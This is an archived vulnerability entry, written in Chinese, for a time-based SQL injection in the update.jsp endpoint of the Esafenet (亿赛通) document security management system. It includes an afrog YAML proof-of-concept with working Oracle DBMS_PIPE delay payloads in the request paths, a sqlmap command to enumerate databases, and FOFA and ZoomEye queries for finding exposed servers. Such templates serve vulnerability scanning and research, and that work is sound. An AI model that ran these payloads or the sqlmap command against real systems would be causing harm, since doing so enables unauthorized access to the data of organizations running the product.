---
title: 'esafenet-update-time-sqli-2: 亿赛通文档安全管理系统update.jsp sql时间注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通文档安全管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-update-time-sqli-2.yaml
biupoc_url: https://poc.biu.life/ti/kldwhjqHQgjYsDQfqkgg-HizKASABavPEjfJ_hitQOyGi5WqkOsC1g009K8fKO29px_EE7HD2R6fTQht_YsSy8hoQG0QdePxjHoOqG9gNfXTwNXLaxJmGffaNF6thoji-SMzndI4leMkjmsY5xC9uw
references:
- https://blog.csdn.net/hackzkaq/article/details/133923151
- https://cn-sec.com/archives/2120821.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9Aupdate%E6%8E%A5%E5%8F%A3sql%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/2952434.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.cnblogs.com/fuchangjiang/p/17718515.html
- https://cve.imfht.com/detail/CVE-2024-10500
- https://www.cnvd.org.cn/patchInfo/show/532106
---

# esafenet-update-time-sqli-2: 亿赛通文档安全管理系统update.jsp sql时间注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kldwhjqHQgjYsDQfqkgg-HizKASABavPEjfJ_hitQOyGi5WqkOsC1g009K8fKO29px_EE7HD2R6fTQht_YsSy8hoQG0QdePxjHoOqG9gNfXTwNXLaxJmGffaNF6thoji-SMzndI4leMkjmsY5xC9uw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通文档安全管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统update.jsp存在延迟注入。python3 sqlmap.py -u "https://xxxxx/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3)" --batch --dbsfofa: title="电子文档安全管理系统" && product="亿赛通-电子文档安全管理系统"zoomeye: app:"亿赛通电子文档安全管理系统"

## PoC

```yaml
id: esafenet-update-time-sqli-2

info:
  name: 亿赛通文档安全管理系统update.jsp sql时间注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    亿赛通电子文档安全管理系统update.jsp存在延迟注入。
    python3 sqlmap.py -u "https://xxxxx/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3)" --batch --dbs
    fofa: title="电子文档安全管理系统" && product="亿赛通-电子文档安全管理系统"
    zoomeye: app:"亿赛通电子文档安全管理系统"
  reference:
    - https://mp.weixin.qq.com/s/ClWs4d3l_2ZsNvCJFiY9gg
  tags: esafenet,sqli
  created: 2023/10/18

rules:
  r0:
    request:
      method: GET
      path: "/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3) AND 4546=DBMS_PIPE.RECEIVE_MESSAGE(CHR(87)||CHR(88)||CHR(86)||CHR(83),2)-- aUVF"
    expression: response.body.bcontains(b'激活成功！激活人数为') && response.latency <= 7000 &&  response.latency >= 6000
  r1:
    request:
      method: GET
      path: "/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3) AND 4546=DBMS_PIPE.RECEIVE_MESSAGE(CHR(87)||CHR(88)||CHR(86)||CHR(83),4)-- aUVF"
    expression: response.body.bcontains(b'激活成功！激活人数为') && response.latency <= 13000 &&  response.latency >= 12000
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_esafenet-update-time-sqli-2-亿赛通文档安全管理系统update-jsp-sql时间注入.yaml`](../../pocs/2025/2025_esafenet-update-time-sqli-2-亿赛通文档安全管理系统update-jsp-sql时间注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-update-time-sqli-2.yaml
- https://blog.csdn.net/hackzkaq/article/details/133923151
- https://cn-sec.com/archives/2120821.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9Aupdate%E6%8E%A5%E5%8F%A3sql%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/2952434.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.cnblogs.com/fuchangjiang/p/17718515.html
- https://cve.imfht.com/detail/CVE-2024-10500
- https://www.cnvd.org.cn/patchInfo/show/532106
